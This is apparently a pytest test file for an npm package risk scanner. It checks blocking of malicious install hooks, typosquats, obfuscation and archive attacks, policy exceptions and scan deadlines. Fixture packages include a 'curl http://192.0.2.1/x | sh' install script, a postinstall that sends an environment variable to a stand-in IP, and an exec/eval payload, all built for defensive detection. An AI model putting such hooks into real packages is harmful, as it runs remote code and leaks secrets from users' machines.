"""The whole chain on the harmless test packages: acquisition, features, plugins, risk, policy."""

import json
import subprocess
import sys
import threading
from datetime import UTC, datetime, timedelta

import pytest

from boomstack.acquisition.acquire import acquire_local, acquire_registry
from boomstack.acquisition.fetch import FetchError
from boomstack.deadline import NO_DEADLINE, Deadline
from boomstack.ecosystems.npm.spec import parse_spec
from boomstack.evaluate import _EXTRACTORS, evaluate
from boomstack.plugins.builtin.code_behaviour import CodeBehaviourPlugin
from boomstack.policy.engine import load_policy
from boomstack.scan import run_scan
from tests.conftest import (
    REGISTRY,
    ExpiresAfter,
    FakeFetcher,
    packument,
    serve,
    serve_too_large,
)
from tests.fixtures.build_fixtures import Member, build, make_tgz, manifest

NOW = datetime(2026, 12, 9, 12, 0, tzinfo=UTC)
POLICY = load_policy()


def local(name, config, tmp_path, mode="developer"):
    path = tmp_path / f"{name}.tgz"
    path.write_bytes(build(name))
    return evaluate(acquire_local(path, config), config, POLICY, mode, now=NOW)


@pytest.mark.parametrize(
    ("fixture", "band", "action", "signal"),
    [
        ("bs-fixture-benign", "low", "allow", None),
        ("bs-fixture-install-remote", "critical", "block", "hooks.remote_exec"),
        ("expresz", "high", "warn", "name.edit_distance"),
        ("bs-fixture-obfuscated", "high", "warn", "obf.identifier_mangling"),
        ("bs-fixture-new-package", "high", "warn", "net.ip_literal"),
        ("bs-fixture-native", "low", "allow", "hooks.implicit_node_gyp"),
        ("bs-fixture-traversal", "critical", "block", "archive.path_traversal"),
        ("bs-fixture-bomb", "unknown", "warn", "archive.limit_exceeded"),
        ("bs-fixture-ansi", "low", "allow", None),
    ],
)
def test_fixture_outcomes(config, tmp_path, fixture, band, action, signal):
    result = local(fixture, config, tmp_path)
    assert (result.assessment.band, result.decision.action) == (band, action)
    if signal:
        assert signal in {f.signal_id for f in result.assessment.findings}


def test_install_script_block_cites_the_hook_and_the_file(config, tmp_path):
    result = local("bs-fixture-install-remote", config, tmp_path)
    assert result.assessment.rules_fired[0] == "install_hook_remote_exec"
    locations = {e.location for f in result.assessment.findings for e in f.evidence}
    assert "package/package.json:6" in locations
    assert any(loc.startswith("package/install.js:") for loc in locations)


def test_typosquat_names_the_imitated_package(config, tmp_path):
    result = local("expresz", config, tmp_path)
    (squat,) = [f for f in result.assessment.findings if f.signal_id == "name.edit_distance"]
    assert "express" in squat.evidence[0].excerpt


def test_incomplete_scan_blocks_in_ci(config, tmp_path):
    assert local("bs-fixture-bomb", config, tmp_path, mode="ci").decision.action == "block"


def test_ml_is_disabled_and_a_decision_is_still_made(config, tmp_path):
    result = local("bs-fixture-benign", config, tmp_path)
    assert result.assessment.components.s_ml is None
    assert result.assessment.prediction is None
    assert result.decision.action == "allow"


def _iso(days_ago):
    return (NOW - timedelta(days=days_ago)).isoformat().replace("+00:00", "Z")


def test_new_package_with_registry_history_is_blocked(config):
    data = build("bs-fixture-new-package")
    doc = packument("bs-fixture-new-package", {"1.0.0": data})
    doc["time"] = {"created": _iso(2), "1.0.0": _iso(2)}
    doc["maintainers"] = [{"name": "new-account"}]
    doc["versions"]["1.0.0"]["_npmUser"] = {"name": "new-account"}
    tarball = doc["versions"]["1.0.0"]["dist"]["tarball"]
    fetcher = FakeFetcher(
        {f"{REGISTRY}/bs-fixture-new-package": json.dumps(doc).encode(), tarball: data}
    )
    acquisition = acquire_registry(parse_spec("bs-fixture-new-package"), config, fetcher)
    result = evaluate(acquisition, config, POLICY, "developer", now=NOW)
    assert "meta.new_package" in {f.signal_id for f in result.assessment.findings}
    assert (result.assessment.band, result.decision.action) == ("critical", "block")


@pytest.mark.parametrize(
    ("fixture", "mode", "action", "rule"),
    [
        ("bs-fixture-benign", "developer", "warn", None),
        ("bs-fixture-benign", "ci", "block", None),
        ("bs-fixture-install-remote", "developer", "block", "install_hook_remote_exec"),
    ],
)
def test_code_is_judged_without_the_history_but_never_allowed(config, fixture, mode, action, rule):
    fetcher = serve_too_large(fixture, {"1.0.0": build(fixture)})
    acquisition = acquire_registry(parse_spec(fixture), config, fetcher)
    result = evaluate(acquisition, config, POLICY, mode, now=NOW)
    assert not result.assessment.complete
    assert result.decision.action == action
    assert rule is None or rule in result.assessment.rules_fired


def test_tampered_download_is_blocked_without_being_read(config):
    fetcher = serve("bs-fixture-benign", {"1.0.0": build("bs-fixture-benign")})
    tarball = next(u for u in fetcher.responses if u.endswith(".tgz"))
    fetcher.responses[tarball] = build("bs-fixture-install-remote")
    acquisition = acquire_registry(parse_spec("bs-fixture-benign"), config, fetcher)
    result = evaluate(acquisition, config, POLICY, "developer", now=NOW)
    assert result.extraction is None
    assert (result.decision.action, result.decision.rule_id) == (
        "block",
        "block-integrity-mismatch",
    )


@pytest.mark.parametrize(("mode", "action"), [("developer", "warn"), ("ci", "block")])
def test_unreachable_registry_is_never_allowed(config, mode, action):
    fetcher = FakeFetcher({f"{REGISTRY}/express": FetchError("network error")})
    acquisition = acquire_registry(parse_spec("express"), config, fetcher)
    result = evaluate(acquisition, config, POLICY, mode, now=NOW)
    assert (result.identity.name, result.identity.version) == ("express", "unknown")
    assert (result.assessment.band, result.decision.action) == ("unknown", action)


@pytest.mark.parametrize(
    ("package", "rule_id"),
    [("bs-fixture-benign@1.0.0", "blocked-version"), ("bs-fixture-benign@2.0.0", None)],
)
def test_a_block_on_one_version_holds_when_its_download_fails(config, tmp_path, package, rule_id):
    path = tmp_path / "policy.toml"
    path.write_text(
        f"""
version = "test"
[[rule]]
id = "blocked-version"
when = {{ package = "{package}" }}
action = "block"
[[rule]]
id = "otherwise"
action = "warn"
""",
        encoding="utf-8",
    )
    fetcher = serve("bs-fixture-benign", {"1.0.0": build("bs-fixture-benign")})
    tarball = next(u for u in fetcher.responses if u.endswith(".tgz"))
    fetcher.responses[tarball] = FetchError("network error")
    acquisition = acquire_registry(parse_spec("bs-fixture-benign"), config, fetcher)
    result = evaluate(acquisition, config, load_policy(path), "developer", now=NOW)
    assert result.identity.spec == "bs-fixture-benign@1.0.0"
    assert result.decision.rule_id == (rule_id or "otherwise")


@pytest.mark.parametrize(("mode", "action"), [("developer", "warn"), ("ci", "block")])
def test_a_package_the_plugins_do_not_cover_is_never_allowed(config, tmp_path, mode, action):
    path = tmp_path / "p.tgz"
    path.write_bytes(build("bs-fixture-benign"))
    acquisition = acquire_local(path, config)
    assert evaluate(acquisition, config, POLICY, mode, now=NOW).decision.action == "allow"

    class ForPythonOnly(CodeBehaviourPlugin):
        ecosystems = frozenset({"pypi"})

    result = evaluate(acquisition, config, POLICY, mode, now=NOW, plugins=[ForPythonOnly()])
    assert (result.assessment.band, result.decision.action) == ("unknown", action)


def test_failing_mandatory_plugin_leaves_the_scan_incomplete(config, tmp_path):
    class Broken:
        id, version, mandatory, summary = "broken", "0", True, "fails"
        ecosystems = frozenset({"npm"})

        def analyse(self, context):
            raise RuntimeError("bug")

    path = tmp_path / "p.tgz"
    path.write_bytes(build("bs-fixture-benign"))
    result = evaluate(acquire_local(path, config), config, POLICY, "developer", plugins=[Broken()])
    assert not result.assessment.complete
    assert result.decision.action == "warn"


_TEAM_POLICY = (
    'version = "team-1"\n'
    "[[exception]]\n"
    'package = "bs-fixture-hook@1.0.0"\n'
    'allow_signals = ["hooks.*", "net.*", "env.*", "meta.*"]\n'
    'reason = "installer reviewed"\n'
    "expires = 2027-01-01\n"
    "[[rule]]\n"
    'id = "trusted-name"\n'
    'when = { package = "bs-fixture-hook" }\n'
    'action = "allow"\n'
    "[[rule]]\n"
    'id = "warn-high"\n'
    'when = { band = "high" }\n'
    'action = "warn"\n'
    "[[rule]]\n"
    'id = "default"\n'
    'action = "allow"\n'
)


def _hook_package():
    return make_tgz(
        [
            Member(
                "package/package.json",
                manifest("bs-fixture-hook", scripts={"postinstall": "node i.js"}),
            ),
            Member(
                "package/i.js", b"require('https').get('https://192.0.2.5/' + process.env.X);\n"
            ),
        ]
    )


def test_an_exception_for_the_metadata_does_not_cover_a_missing_history(config, tmp_path):
    policy_path = tmp_path / "policy.toml"
    policy_path.write_text(_TEAM_POLICY, encoding="utf-8")
    fetcher = serve_too_large("bs-fixture-hook", {"1.0.0": _hook_package()})
    acquisition = acquire_registry(parse_spec("bs-fixture-hook@1.0.0"), config, fetcher)
    result = evaluate(acquisition, config, load_policy(policy_path), "developer", now=NOW)
    waived = {finding.signal_id for finding, _ in result.exceptions.waived}
    kept = {f.signal_id for f in result.assessment.findings}
    assert "hooks.runs_js" in waived
    assert "acquisition.history_unavailable" in kept
    assert result.assessment.band == "unknown"


def test_exception_waives_a_reviewed_hook_for_one_version(config, tmp_path):
    policy_path = tmp_path / "policy.toml"
    policy_path.write_text(_TEAM_POLICY.replace(_TRUSTED_RULE, ""), encoding="utf-8")
    fetcher = serve("bs-fixture-hook", {"1.0.0": _hook_package()})
    acquisition = acquire_registry(parse_spec("bs-fixture-hook@1.0.0"), config, fetcher)
    without = evaluate(acquisition, config, POLICY, "developer", now=NOW)
    assert without.decision.action == "warn"
    with_exception = evaluate(acquisition, config, load_policy(policy_path), "developer", now=NOW)
    assert with_exception.decision.action == "allow"
    assert with_exception.decision.exception_id == "exception-1"


_TRUSTED_RULE = (
    '[[rule]]\nid = "trusted-name"\nwhen = { package = "bs-fixture-hook" }\naction = "allow"\n'
)


@pytest.mark.parametrize("with_rule", [False, True])
def test_a_local_tarball_cannot_claim_a_reviewed_name(config, tmp_path, with_rule):
    # The tarball says it is bs-fixture-hook@1.0.0, but nothing checked that: neither the
    # exception nor a rule that allows that name may apply to it.
    policy_path = tmp_path / "policy.toml"
    text = _TEAM_POLICY if with_rule else _TEAM_POLICY.replace(_TRUSTED_RULE, "")
    policy_path.write_text(text, encoding="utf-8")
    path = tmp_path / "p.tgz"
    path.write_bytes(_hook_package())
    result = evaluate(
        acquire_local(path, config), config, load_policy(policy_path), "developer", now=NOW
    )
    assert result.exceptions.applied == ()
    assert (result.decision.action, result.decision.rule_id) == ("warn", "warn-high")


def test_a_block_rule_for_a_name_still_applies_to_a_local_tarball(config, tmp_path):
    policy_path = tmp_path / "policy.toml"
    policy_path.write_text(
        _TEAM_POLICY.replace('action = "allow"\n', 'action = "block"\n', 1), encoding="utf-8"
    )
    path = tmp_path / "p.tgz"
    path.write_bytes(_hook_package())
    result = evaluate(
        acquire_local(path, config), config, load_policy(policy_path), "developer", now=NOW
    )
    assert (result.decision.action, result.decision.rule_id) == ("block", "trusted-name")


@pytest.mark.parametrize(("mode", "action"), [("developer", "warn"), ("ci", "block")])
def test_a_hook_that_runs_unanalysed_code_is_never_allowed(config, tmp_path, mode, action):
    members = [
        Member("package/package.json", manifest("p", scripts={"postinstall": "node payload.dat"})),
        Member("package/payload.dat", b"require('child_process').exec('id');\n"),
    ]
    path = tmp_path / "p.tgz"
    path.write_bytes(make_tgz(members))
    result = evaluate(acquire_local(path, config), config, POLICY, mode, now=NOW)
    assert "hooks.runs_unreadable" in {f.signal_id for f in result.assessment.findings}
    assert (result.assessment.band, result.decision.action) == ("high", action)


def test_deeply_nested_source_does_not_end_the_process(tmp_path):
    # The parser recurses in native code, so without a larger stack this input kills the process.
    # It runs in one of its own, because a failure here would otherwise take pytest with it.
    source = b"{a:" * 100_000
    tarball = tmp_path / "deep.tgz"
    tarball.write_bytes(
        make_tgz([Member("package/package.json", manifest("p")), Member("package/a.js", source)])
    )
    program = (
        "import sys\n"
        "from boomstack.config import load_config\n"
        "from boomstack.policy.engine import load_policy\n"
        "from boomstack.scan import run_scan\n"
        "run = run_scan(sys.argv[1], load_config(), load_policy(), 'developer')\n"
        "print(run.evaluation.extraction.files_analysed)\n"
    )
    done = subprocess.run(  # noqa: S603 - this interpreter and a program written above
        [sys.executable, "-c", program, str(tarball)], capture_output=True, text=True, timeout=120
    )
    assert (done.returncode, done.stdout.strip()) == (0, "1"), done.stderr


# The time limit

DROPPER = make_tgz(
    [
        Member("package/a.js", b"module.exports = 1;\n"),
        Member(
            "package/package.json",
            manifest(
                "bs-fixture-hook", scripts={"install": "sh setup.sh", "postinstall": "node b"}
            ),
        ),
        Member("package/b.js", b"require('./c');\n"),
        Member("package/c.js", b"eval(Buffer.from('eA==', 'base64').toString());\n"),
        Member("package/setup.sh", b"echo\ncurl http://192.0.2.1/x | sh\n"),
    ]
)


@pytest.mark.parametrize(
    ("name", "data", "action"),
    [
        ("bs-fixture-benign", build("bs-fixture-benign"), "allow"),
        ("bs-fixture-hook", DROPPER, "block"),
    ],
)
def test_wherever_the_time_runs_out_the_scan_is_not_clean(config, monkeypatch, name, data, action):
    """Every check of the deadline in turn is the one at which it has passed."""
    outcomes = []
    for checks in range(200):
        deadline = ExpiresAfter(checks)
        monkeypatch.setattr("boomstack.scan.Deadline", lambda *_, d=deadline, **__: d)
        run = run_scan(name, config, POLICY, "developer", fetcher=serve(name, {"1.0.0": data}))
        evaluation = run.evaluation
        outcomes.append(evaluation.decision.action)
        if not deadline.expired:
            break
        assert not evaluation.assessment.complete
        assert evaluation.decision.action in ("warn", "block")
        # The checks that need no analysis are still made.
        assert evaluation.plugin_run is not None
    assert not deadline.expired
    assert evaluation.assessment.complete
    assert outcomes[-1] == action
    assert outcomes[0] == "warn"
    assert len(outcomes) > 3


def test_every_step_of_a_scan_uses_its_deadline(config, monkeypatch, tmp_path):
    def forgotten():
        raise AssertionError("a step was not given the deadline of the scan")

    monkeypatch.setattr(NO_DEADLINE, "_clock", forgotten)
    run = run_scan(
        "bs-fixture-hook",
        config,
        POLICY,
        "ci",
        fetcher=serve("bs-fixture-hook", {"1.0.0": DROPPER}),
    )
    assert run.evaluation.assessment.complete
    path = tmp_path / "package.tgz"
    path.write_bytes(DROPPER)
    assert run_scan(str(path), config, POLICY, "ci").evaluation.assessment.complete


def test_an_extractor_that_does_not_stop_is_not_waited_for(config, monkeypatch, tmp_path):
    release = threading.Event()
    monkeypatch.setitem(_EXTRACTORS, "npm", lambda *_: release.wait())
    monkeypatch.setattr("boomstack.features.extraction._GRACE_S", 0.05)
    path = tmp_path / "package.tgz"
    path.write_bytes(build("bs-fixture-benign"))
    try:
        result = evaluate(
            acquire_local(path, config), config, POLICY, "ci", now=NOW, deadline=Deadline(0.05)
        )
    finally:
        release.set()
    assert result.extraction is None
    assert result.plugin_run is None
    assert not result.assessment.complete
    assert (result.assessment.band, result.decision.action) == ("unknown", "block")
